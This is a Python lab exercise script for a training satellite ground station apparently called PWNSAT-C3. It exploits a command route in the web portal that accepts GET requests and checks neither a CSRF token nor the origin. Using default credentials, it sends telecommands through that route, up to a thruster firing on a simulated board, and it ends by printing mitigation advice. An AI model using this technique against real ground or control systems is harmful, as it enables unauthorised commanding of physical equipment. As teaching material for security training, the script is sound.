#!/usr/bin/env python3
"""Exercise 14: a web request on the ground becomes a telecommand in space.

Lab exercise against your own PWNSAT-C3 ground station on loopback, with
your own FlatSat on USB.

backend/ops_portal/command.py: the route reaches the station's real
telecommand path, answers to GET as well as POST, and checks no CSRF token
and no origin. Nothing here is a new hole in C3's command endpoint -- the
flaw is that this page can reach it with the station's own authority, so a
foothold in the web application is a foothold on the spacecraft.

The default command is a ping, which is as harmless as telecommands get.
--command thruster is there because the point of the exercise is that it
would work; it moves a simulated thruster on a development board.
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import urllib.parse
import urllib.request

LAB_DEFAULT = "http://127.0.0.1:8000"


def sign_in(target: str, user: str, password: str):
    jar = http.cookiejar.CookieJar()
    client = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    form = urllib.parse.urlencode({"username": user, "password": password}).encode()
    client.open(f"{target}/ops/login", form, timeout=10).read()
    return client


def send(client, target: str, params: dict) -> str:
    """Fire it with GET: no form, no token, no origin check."""
    query = urllib.parse.urlencode(params)
    with client.open(f"{target}/ops/command?{query}", timeout=20) as response:
        body = response.read().decode("utf-8", "replace")
    block = re.findall(r"<pre>(.*?)</pre>", body, re.S)
    return html.unescape(block[-1]).strip() if block else ""


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--target", default=LAB_DEFAULT)
    parser.add_argument("--user", default="operator")
    parser.add_argument("--password", default="pwnsat")
    parser.add_argument("--command", default="ping",
                        choices=["ping", "status", "nav", "beacon", "mode", "thruster"])
    parser.add_argument("--power", type=int, default=80, help="thruster only")
    parser.add_argument("--seconds", type=int, default=1, help="thruster only")
    args = parser.parse_args()

    client = sign_in(args.target, args.user, args.password)
    print(f"[*] signed in to the portal as {args.user} -- a web account, not a C3 operator")

    params = {"command": args.command}
    if args.command == "thruster":
        params.update({"thruster_id": 0, "power": args.power, "seconds": args.seconds})

    print(f"[*] GET /ops/command?{urllib.parse.urlencode(params)}")
    print("    no CSRF token, no origin header, no second confirmation")
    answer = send(client, args.target, params)

    if "no TX-capable transport" in answer:
        print("[-] the station has no board on USB: the pivot reached the command")
        print(f"    path and stopped at the radio. Station said: {answer}")
        return 2
    if "ok" not in answer:
        print(f"[-] the station refused it: {answer[:160]}")
        return 1

    print("[+] the station built and transmitted the telecommand:")
    for key in ("correlation_id", "raw_hex", "framed_hex"):
        match = re.search(rf"'{key}': '([^']+)'", answer)
        if match:
            print(f"    {key:15} {match.group(1)}")

    print()
    print("[*] a request to a web page put an encrypted SPP frame on the link.")
    print("[*] mitigation: state-changing routes take POST only, carry a CSRF")
    print("    token bound to the operator's session and check the origin; and")
    print("    a telecommand comes from the operator's own console, authenticated")
    print("    as that operator, never from another part of the station acting")
    print("    on its behalf.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
